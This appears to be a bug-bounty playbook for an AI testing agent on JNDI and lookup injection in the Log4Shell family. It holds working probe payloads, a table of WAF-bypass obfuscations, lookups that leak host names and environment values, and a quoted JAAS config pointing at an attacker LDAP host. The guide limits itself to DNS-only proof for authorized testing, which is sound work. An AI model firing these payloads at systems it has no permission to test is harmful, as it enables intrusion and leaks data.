---
name: jndi_injection
description: JNDI and expression-lookup injection — Log4Shell-style ${jndi:} lookups in logged input, Spring/JNDI datasource and JAAS configuration abuse, Text4Shell/Commons interpolation, with safe DNS-only proof
---

# JNDI / Lookup Injection (Log4Shell family)

Some Java libraries evaluate lookup syntax inside strings: Log4j 2 `${jndi:ldap://...}`
(CVE-2021-44228, < 2.15/2.16), Apache Commons Text `${script:...}`/`${dns:...}`
(CVE-2022-42889, < 1.10), Log4j 1.x `JMSAppender`/`JNDIRealm` configs, Spring
Cloud Function SpEL routing headers, and any feature that lets users configure a
JNDI name or JAAS module (Kafka Connect, JDBC URLs, H2 console). The proof for
bug bounty is a **DNS callback** — not a shell.

## Attack surface

Anything a Java backend might log or interpolate: `User-Agent`, `Referer`,
`X-Forwarded-For`, `X-Api-Version`, `Authorization` (username part), login
username, search terms, `Accept-Language`, cookies, JSON fields, file names,
email addresses, SNI/hostnames in mail servers, chat messages, device names.

Products historically affected: VMware vCenter/Horizon, Apache Solr, Druid,
Struts, Flink, Elasticsearch (old), Minecraft servers, UniFi, Jamf, MobileIron,
Ghidra server, many internal Java admin consoles. Fingerprint first
(`tech_detect`, `cve_queue`).

Configuration-level JNDI: Kafka Connect connector configs (`sasl.jaas.config` with
`JndiLoginModule`), JDBC URLs in "add data source" features
(`jdbc:h2:...INIT=RUNSCRIPT`, PostgreSQL `socketFactory`, MySQL
`autoDeserialize`), Spring `spring.datasource.jndi-name`.

## Detection — probe and signal

Use a unique subdomain per injection point so callbacks identify the field:

```
${jndi:ldap://ua.<id>.<interactsh-host>/a}
${jndi:dns://xff.<id>.<interactsh-host>}
```

| Bypass form (WAFs block the plain string) | Notes |
|---|---|
| `${${lower:j}ndi:${lower:l}dap://h/a}` | lookup nesting |
| `${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://h/a}` | default-value syntax |
| `${jndi:${lower:l}${lower:d}a${lower:p}://h/a}` | |
| `${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap${env:NaN:-:}//h/a}` | |
| `${jndi:dns://${hostName}.h}` / `${jndi:ldap://${env:USER}.h/a}` | leaks the host name / an env var in the DNS label — proves evaluation and that data flows |
| Commons Text: `${dns:address|<id>.h}` / `${url:UTF-8:http://h/}` | CVE-2022-42889 |
| Spring Cloud Function: header `spring.cloud.function.routing-expression: T(java.net.InetAddress).getByName("<id>.h")` | CVE-2022-22963 |

Spray with `nuclei -tags log4j,jndi` or a header list via `ffuf`, but keep rates
low. Callbacks can arrive minutes later (async log processing) — keep
`interactsh-client` running and correlate by subdomain id.

| Signal | Meaning |
|---|---|
| DNS query for `<id>.<host>` from target IP space | lookup evaluated (vulnerable) — even DNS-only is the finding |
| LDAP connection (TCP 389/1389) after DNS | outbound LDAP allowed → RCE likely possible on old JDKs or via deserialization gadgets |
| DNS from a third-party resolver (Google, Cloudflare) | still the target resolving; confirm with a `${hostName}` label |

## Exploitation boundary

RCE requires serving a malicious LDAP/RMI reference (JNDIExploit, `marshalsec`) or a
deserialization gadget for modern JDKs. **Do not do this on bug bounty targets**
unless the program explicitly allows RCE proof; the DNS callback carrying
`${hostName}` or `${java:version}` is accepted as critical by programs that
remember Log4Shell. If RCE proof is permitted, return a reference that runs a
single DNS lookup (`nslookup <id>.h`) rather than a shell.

## Real-world patterns

`search_disclosed_reports(query="log4j jndi")`:

- Acronis #1425474, #1430622; DoD #1429014; Judge.me #1427589; Adobe #1442644; MTN #1425565 — Log4Shell via headers and form fields.
- Aiven #1529790 — Kafka Connect RCE through a SASL JAAS `JndiLoginModule` configuration.

## Proof standard

- The request with the payload, the field it was in, and interactsh logs showing the DNS (and LDAP, if any) callback from the target with your unique id and an evaluated value (`${hostName}`/`${java:version}`).
- Fingerprint/version evidence for the component.

## Anti-patterns

- Reporting callbacks that came from a security scanner/link-preview bot (check source IP/ASN and timing; repeat once).
- Mass-spraying every header on every host at high rate.
- Running JNDIExploit shells on production.

## Tells from disclosed reports

About 12 Log4Shell reports (Dec 2021 to 2022), mostly DoD, Acronis, MTN; only a few paid ($50 to $1,000).

- **A bare DNS hit is not enough on some programs.** Krisp closed #1431624 as invalid: the canary token resolved, but no `${hostName}` came back, so it was only a scanner/resolver touching the string. Always send `${jndi:ldap://${hostName}.<id>.<oast>/a}` and show the evaluated label (`ng01-cloud-elk-ls-vm01` in Acronis #1459714).
- **Leak a real value, not just a hostname.** `${sys:user.name}` returned `solr` on forum.acronis.com (#1430622); `${env:...}` and `${java:version}` work too. Use them to prove evaluation without touching the box.
- **The URL path and query are as good as headers.** Hits came from `?x=${jndi:...}` (MTN #1425563, DoD #1624137), a login username field (DoD #1423496), a search parameter with the nested form `${j${main:\k5:-Nd}i${spring:k5:-:}ldap://...}`, and Solr `/solr/admin/collections?action=${jndi:ldap://${hostName}.<oast>/a}` (DoD #1631370). URL-encode `$ { }` when the proxy mangles them (`%24%7bjndi%3aldap...`, DoD #1429014).
- **Do not forget non-default ports.** The MTN host answered only on 8080 and 8443, not 80/443; sweep all web ports of the host.
- **Mass-scan then confirm by hand.** `log4j-scan` (about 30 headers plus query) and the nuclei CVE-2021-44228 template found most of these; the reports that held up named the exact header or parameter that fired. Callbacks can be late; the Acronis write-up says so and lists alternatives (dig.pm, dnslog.cn, pingb.in, canarytokens) when Collaborator is blocked.
- **JNDI outside Log4j: config-level sinks.** Debezium/Kafka Connect accepted `database.history.producer.sasl.jaas.config=com.sun.security.auth.module.JndiLoginModule required user.provider.url="ldap://attacker"...`; the server fetched and deserialized the LDAP reply, and a Scala `System.setProperty` gadget re-enabled CommonsCollections to get a shell (Aiven #1529790, $5,000). Check any API that accepts JAAS strings, JDBC URLs or datasource definitions.
- **Copy the payload from your request log.** Acronis #1425474 (critical, $1,000) printed `${jdni:...}` in its repro text; a misspelled string will never fire, so paste the exact bytes that triggered the callback.
